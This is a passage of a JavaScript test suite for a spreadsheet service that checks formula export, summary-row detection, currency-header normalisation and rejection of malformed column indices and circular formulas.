    const svc = new SheetStudioService({ defaultOutputDir: dir });
    const opened = await svc.open({
      name: '纯数值表',
      headers: ['Q1', 'Q2'],
      rows: [[10, 20], [30, 40]],
    });
    assert.equal(opened.ok, true);

    // .get() accepts both string and object
    assert.equal(svc.get(opened.sessionId)?.sessionId, opened.sessionId);
    assert.equal(svc.get({ sessionId: opened.sessionId })?.sessionId, opened.sessionId);

    // Add derived column Q2-Q1 to verify formula column-letter shift (+1)
    await svc.transform({
      sessionId: opened.sessionId,
      op: { type: 'derive', name: '差额', kind: 'diff', leftColIndex: 1, rightColIndex: 0 },
    });

    const exp1 = await svc.exportFormulaXlsx({ sessionId: opened.sessionId, outputDir: dir });
    assert.equal(exp1.ok, true);
    const buf1 = fs.readFileSync(exp1.path);
    const xml1 = await (await JSZip.loadAsync(buf1)).file('xl/worksheets/sheet1.xml').async('string');
    assert.ok(xml1.includes('<f>C2-B2</f>'), 'derived formula must shift to C2-B2');
    assert.ok(xml1.includes('<f>SUM(B2:B3)</f>'));
    assert.ok(xml1.includes('<f>AVERAGE(B2:B3)</f>'));

    const parsed1 = await readXlsx(buf1);
    assert.deepEqual(parsed1[0].rows[0], ['项目', 'Q1', 'Q2', '差额']);
    assert.equal(parsed1[0].rows[3][0], '合计');
    assert.equal(parsed1[0].rows[3][1], '40');
    assert.equal(parsed1[0].rows[3][2], '60');
    assert.equal(parsed1[0].rows[3][3], '20');
    assert.equal(parsed1[0].rows[4][0], '均值');

    // Re-open + re-export is 100% idempotent (no second '项目' column, no double-sum)
    const reopen = await svc.open({ filePath: exp1.path });
    const exp2 = await svc.exportFormulaXlsx({ sessionId: reopen.sessionId, outputDir: dir });
    const parsed2 = await readXlsx(fs.readFileSync(exp2.path));
    assert.deepEqual(parsed2[0].rows, parsed1[0].rows);
  });
});

describe('Track 2: Iteration 3 Adversarial Regressions (Items 1, 2, 3, 6, 7, 10)', () => {
  it('Iter3-Item1: SUMMARY_LABEL_RE prevents silent data-row deletion on multi-word names like Total Recall & 合计 中心', async () => {
    const truePositives = [
      '合计', '总计', '小计', '汇总', '总和', '均值', '平均', '平均值', '总计行', '合计行',
      '合计(万元)', '合计：', 'Total', 'Subtotal', 'Sub-Total', 'Grand Total', 'Average',
      'Avg.', 'Sum', 'Summary', 'Total (USD)', 'Grand Total:',
    ];
    for (const lbl of truePositives) {
      assert.equal(isSummaryRow([lbl, 120]), true, `expected true positive for "${lbl}"`);
    }

    const falsePositives = [
      'Total Recall', 'Total War', 'Total Energies', 'Average Joe', 'Sum Zero',
      'Summary Dashboard', '合计 中心', '平均单价', '汇总报表', 'TotalCost',
    ];
    for (const lbl of falsePositives) {
      assert.equal(isSummaryRow([lbl, 120]), false, `expected false positive rejected for "${lbl}"`);
    }

    const dir = makeTmpDir('zhidian-sheet-movies-');
    const svc = new SheetStudioService({ defaultOutputDir: dir });
    const opened = await svc.open({
      name: 'Movies',
      headers: ['Title', 'BoxOffice'],
      rows: [['Total Recall', 120], ['Blade Runner', 150], ['Dune', 200]],
    });
    assert.equal(opened.ok, true);
    assert.equal(opened.kpis.find((k) => k.id === 'sum-1').rawValue, 470);

    const exp = await svc.exportFormulaXlsx({ sessionId: opened.sessionId, outputDir: dir });
    assert.equal(exp.ok, true);
    const parsed = await readXlsx(fs.readFileSync(exp.path));
    assert.equal(parsed[0].rows.length, 6); // header + 3 movies + 合计 + 均值
    assert.deepEqual(parsed[0].rows[1], ['Total Recall', '120']);
    assert.deepEqual(parsed[0].rows[4], ['合计', '470']);
  });

  it('Iter3-Item2: isSummaryRow detects summary rows when label column index >= 2 without false-matching text-note rows', async () => {
    assert.equal(isSummaryRow([40, 60, '合计']), true);
    assert.equal(isSummaryRow([20, 30, '均值']), true);
    assert.equal(isSummaryRow(['40', '60', '', 'Total']), true);
    assert.equal(isSummaryRow(['', '', '合计']), true);
    // Non-numeric text in another column must NOT be misclassified as a summary row
    assert.equal(isSummaryRow(['云服务', 100, '合计']), false);
    assert.equal(isSummaryRow(['产品A', 100, 'Total']), false);
    assert.equal(isSummaryRow([10, 20, '华东']), false);

    const dir = makeTmpDir('zhidian-sheet-col2-');
    const svc = new SheetStudioService({ defaultOutputDir: dir });

    for (const [name, headers, rows, expectedQ2Sum] of [
      ['Col2Remark', ['Q1', 'Q2', '备注'], [[10, 20, '华东'], [30, 40, '华南']], 60],
      ['Col2Dept', ['Q1', 'Q2', '部门'], [[100, 200, '云服务'], [300, 400, 'AI应用']], 600],
    ]) {
      const o1 = await svc.open({ name, headers, rows });
      assert.equal(o1.ok, true);
      assert.equal(o1.kpis.find((k) => k.id === 'sum-1').rawValue, expectedQ2Sum);

      const e1 = await svc.exportFormulaXlsx({ sessionId: o1.sessionId, outputDir: dir });
      assert.equal(e1.ok, true);
      const p1 = await readXlsx(fs.readFileSync(e1.path));

      const o2 = await svc.open({ filePath: e1.path });
      assert.equal(o2.ok, true);
      assert.equal(o2.kpis.find((k) => k.id === 'sum-1').rawValue, expectedQ2Sum, `${name}: re-open must not double-sum`);

      const e2 = await svc.exportFormulaXlsx({ sessionId: o2.sessionId, outputDir: dir });
      assert.equal(e2.ok, true);
      const p2 = await readXlsx(fs.readFileSync(e2.path));
      assert.deepEqual(p2[0].rows, p1[0].rows, `${name}: re-open + re-export must be 100% idempotent`);
      assert.equal(p2[0].rows.length, 5);
    }
  });

  it('Iter3-Item3: rejects non-integer/prototype col indices cleanly and uses null-prototype derivedCols everywhere', async () => {
    const base = { headers: ['产品', 'Q3', 'Q4'], rows: [['云服务', 100, 150], ['AI', 200, 260]] };
    const badIndices = ['toString', 'length', '__proto__', NaN, null, 1.5, Infinity, -1, 3];

    for (const bad of badIndices) {
      const s = applyTableTransform(base, { type: 'sort', colIndex: bad, direction: 'desc' });
      assert.equal(s.changed, false, `sort must ignore bad colIndex=${String(bad)}`);
      assert.equal(Object.getPrototypeOf(s.derivedCols), null);
      assert.deepEqual(s.rows, base.rows);

      const f = applyTableTransform(base, { type: 'filter', colIndex: bad, operator: 'positive' });
      assert.equal(f.changed, false, `filter must ignore bad colIndex=${String(bad)}`);
      assert.equal(f.rows.length, 2, 'filter must never wipe rows on invalid colIndex');

      const r = applyTableTransform(base, { type: 'rename', colIndex: bad, newName: 'PWN' });
      assert.equal(r.changed, false, `rename must ignore bad colIndex=${String(bad)}`);
      assert.deepEqual(r.headers, base.headers);
      assert.equal(Object.keys(r.headers).length, 3);

      const d1 = applyTableTransform(base, { type: 'derive', kind: 'diff', leftColIndex: bad, rightColIndex: 1, name: 'X' });
      assert.equal(d1.changed, false, `derive must ignore bad leftColIndex=${String(bad)}`);
      assert.equal(d1.headers.length, 3);

      const d2 = applyTableTransform(base, { type: 'derive', kind: 'diff', leftColIndex: 2, rightColIndex: bad, name: 'X' });
      assert.equal(d2.changed, false, `derive must ignore bad rightColIndex=${String(bad)}`);
      assert.equal(d2.headers.length, 3);
    }

    const svc = new SheetStudioService();
    const o = await svc.open({ name: 'NullProto', headers: base.headers, rows: base.rows });
    assert.equal(Object.getPrototypeOf(svc.sessions.get(o.sessionId).derivedCols), null);
    await svc.transform({ sessionId: o.sessionId, op: { type: 'derive', kind: 'diff', leftColIndex: 2, rightColIndex: 1, name: '差额' } });
    assert.equal(Object.getPrototypeOf(svc.sessions.get(o.sessionId).derivedCols), null);
    svc.undo({ sessionId: o.sessionId });
    assert.equal(Object.getPrototypeOf(svc.sessions.get(o.sessionId).derivedCols), null);
  });

  it('Iter3-Item6: prevents self-circular and mutual-circular Excel formulas on derive overwrite & exportFormulaXlsx', async () => {
    const dir = makeTmpDir('zhidian-sheet-cycle-');
    const svc = new SheetStudioService({ defaultOutputDir: dir });

    // Case 1: Self-circular overwrite ("新增Q4列(Q4-Q3)")
    const s1 = await svc.open({ name: 'SelfCycle', headers: ['产品', 'Q3', 'Q4'], rows: [['A', 100, 150], ['B', 200, 260]] });
    await svc.transform({ sessionId: s1.sessionId, instruction: '新增Q4列(Q4-Q3)' });
    const e1 = await svc.exportFormulaXlsx({ sessionId: s1.sessionId, outputDir: dir });
    assert.equal(e1.ok, true);
    const xml1 = await (await JSZip.loadAsync(fs.readFileSync(e1.path))).file('xl/worksheets/sheet1.xml').async('string');
    assert.ok(!xml1.includes('<f>C2-B2</f>'), 'must NOT emit self-circular formula C2=C2-B2');
    assert.ok(!xml1.includes('<f>C3-B3</f>'));
    const p1Fast = await readXlsx(fs.readFileSync(e1.path), { plain: true });
    const p1Dom = await readXlsx(fs.readFileSync(e1.path), { plain: false });
    assert.deepEqual(p1Fast, p1Dom);
    assert.equal(p1Fast[0].rows[1][2], '50');
    assert.equal(p1Fast[0].rows[2][2], '60');

    // Case 2: Mutual-circular 2-step overwrite ("新增差额列(Q4-Q3)" then "新增Q4列(差额+Q3)")
    const s2 = await svc.open({ name: 'MutualCycle', headers: ['产品', 'Q3', 'Q4'], rows: [['A', 100, 150], ['B', 200, 260]] });
    await svc.transform({ sessionId: s2.sessionId, instruction: '新增差额列(Q4-Q3)' });
    await svc.transform({ sessionId: s2.sessionId, instruction: '新增Q4列(差额+Q3)' });
    const e2 = await svc.exportFormulaXlsx({ sessionId: s2.sessionId, outputDir: dir });
    assert.equal(e2.ok, true);
    const xml2 = await (await JSZip.loadAsync(fs.readFileSync(e2.path))).file('xl/worksheets/sheet1.xml').async('string');
    const hasC2Formula = xml2.includes('<c r="C2"><f>D2+B2</f>');
    const hasD2Formula = xml2.includes('<c r="D2"><f>C2-B2</f>');
    assert.equal(hasC2Formula && hasD2Formula, false, 'must NEVER emit mutually circular formulas C2<->D2');
    assert.equal(hasD2Formula, false, 'stale dependent formula D2=C2-B2 must be cleared when C2 is overwritten');

    // Case 3: Defensive exportFormulaXlsx check if session.derivedCols is manually injected with a cycle
    const s3 = await svc.open({ name: 'InjectedCycle', headers: ['产品', 'Q3', 'Q4', '差额'], rows: [['A', 100, 150, 50]] });
    const rawSess = svc.sessions.get(s3.sessionId);
    rawSess.derivedCols[2] = { name: 'Q4', kind: 'sum', operator: '+', leftColIndex: 3, rightColIndex: 1 };
    rawSess.derivedCols[3] = { name: '差额', kind: 'diff', operator: '-', leftColIndex: 2, rightColIndex: 1 };
    const e3 = await svc.exportFormulaXlsx({ sessionId: s3.sessionId, outputDir: dir });
    assert.equal(e3.ok, true);
    const xml3 = await (await JSZip.loadAsync(fs.readFileSync(e3.path))).file('xl/worksheets/sheet1.xml').async('string');
    assert.ok(!xml3.includes('<f>D2+B2</f>') && !xml3.includes('<f>C2-B2</f>'), 'exportFormulaXlsx must defensively drop cyclic derivedCols');
  });

  it('Iter3-Item7 & Item10: eliminates double currency symbols, preserves base currency on roundtrip, and normalizes inline-scaled KPI/chart headers', async () => {
    const currencyCases = [
      ['Sales($)', '$300', '$100'],
      ['Sales(€)', '€300', '€100'],
      ['Sales(£)', '£300', '£100'],
      ['Sales(USD)', '$300', '$100'],
      ['Sales(EUR)', '€300', '€100'],
      ['Sales(GBP)', '£300', '£100'],
      ['收入(¥)', '¥300', '¥100'],
      ['收入(￥)', '¥300', '¥100'],
      ['收入(RMB)', '¥300', '¥100'],
      ['收入(CNY)', '¥300', '¥100'],
      ['收入(美元)', '$300', '$100'],
      ['收入(欧元)', '€300', '€100'],
      ['收入(英镑)', '£300', '£100'],
      ['收入(港元)', 'HK$300', 'HK$100'],
      ['收入(港币)', 'HK$300', 'HK$100'],
      ['收入(HKD)', 'HK$300', 'HK$100'],
      ['收入(HK$)', 'HK$300', 'HK$100'],
    ];
    for (const [hdr, expectedSum, expectedBar0] of currencyCases) {
      const a = analyzeTable(['Item', hdr], [['A', 100], ['B', 200]]);
      const ch = buildChartSpec(['Item', hdr], [['A', 100], ['B', 200]], { type: 'bar' });
      assert.equal(a.kpis.find((k) => k.id === 'sum-1').value, expectedSum, `KPI mismatch for ${hdr}`);
      assert.equal(ch.bars[0].label, expectedBar0, `Bar0 mismatch for ${hdr}`);
    }

    // stripScaleFromHeader preserves base currency for all currencies
    assert.equal(stripScaleFromHeader('Sales($M)'), 'Sales($)');
    assert.equal(stripScaleFromHeader('Sales(USD M)'), 'Sales($)');
    assert.equal(stripScaleFromHeader('收入(万美元)'), '收入(美元)');
    assert.equal(stripScaleFromHeader('Sales(€K)'), 'Sales(€)');
    assert.equal(stripScaleFromHeader('Sales(£M)'), 'Sales(£)');
    assert.equal(stripScaleFromHeader('收入(¥万)'), '收入(¥)');
    assert.equal(stripScaleFromHeader('营收(万元)'), '营收(元)');
    assert.equal(stripScaleFromHeader('营收(亿元)'), '营收(元)');

    // Plain scaled currency header (no inline scale) formats cleanly without double symbol
    const aPlainUsdM = analyzeTable(['Item', 'Sales($M)'], [['A', 2.5], ['B', 1.5]]);
    assert.equal(aPlainUsdM.kpis.find((k) => k.id === 'sum-1').value, '$4M');

    // Full roundtrip: Sales($M) + inline ['$2.5M', '$1.5M'] -> Sheet 1 header 'Sales($)' -> re-open KPI '$4,000,000'
    const dir = makeTmpDir('zhidian-sheet-usd-rt-');
    const svc = new SheetStudioService({ defaultOutputDir: dir });
    const oUsd = await svc.open({
      name: 'USDSales',
      headers: ['Item', 'Sales($M)'],
      rows: [['A', '$2.5M'], ['B', '$1.5M']],
    });
    assert.equal(oUsd.kpis.find((k) => k.id === 'sum-1').label, 'Sales($) 合计');
    assert.equal(oUsd.kpis.find((k) => k.id === 'sum-1').value, '$4,000,000');
    assert.equal(oUsd.chartSpec.series[0].name, 'Sales($)');

    const expUsd = await svc.exportFormulaXlsx({ sessionId: oUsd.sessionId, outputDir: dir });
    const pUsd = await readXlsx(fs.readFileSync(expUsd.path));
    assert.equal(pUsd[0].rows[0][1], 'Sales($)');
    const reopenUsd = await svc.open({ filePath: expUsd.path });
    assert.equal(reopenUsd.kpis.find((k) => k.id === 'sum-1').value, '$4,000,000');

    // Item 10: Redundant Chinese scaled header '营收(万元)' + inline '12.5万'/'7.5万' displays '营收(元)' everywhere
    const aCn = analyzeTable(['区域', '营收(万元)'], [['东', '12.5万'], ['西', '7.5万']]);
    assert.equal(aCn.kpis.find((k) => k.id === 'sum-1').label, '营收(元) 合计');
    assert.equal(aCn.kpis.find((k) => k.id === 'sum-1').value, '200,000 元');
    assert.equal(aCn.kpis.find((k) => k.id === 'avg-1').label, '营收(元) 均值');

    const chCn = buildChartSpec(['区域', '营收(万元)'], [['东', '12.5万'], ['西', '7.5万']], { type: 'bar' });
    assert.equal(chCn.series[0].name, '营收(元)');
    assert.equal(chCn.title, '营收(元)');

    const oCn = await svc.open({ name: '区域营收', headers: ['区域', '营收(万元)'], rows: [['东', '12.5万'], ['西', '7.5万']] });
    const pptCn = svc.toPptSlides({ sessionId: oCn.sessionId });
    assert.equal(pptCn.slides[1].chart.series[0].name, '营收(元)');
  });
});


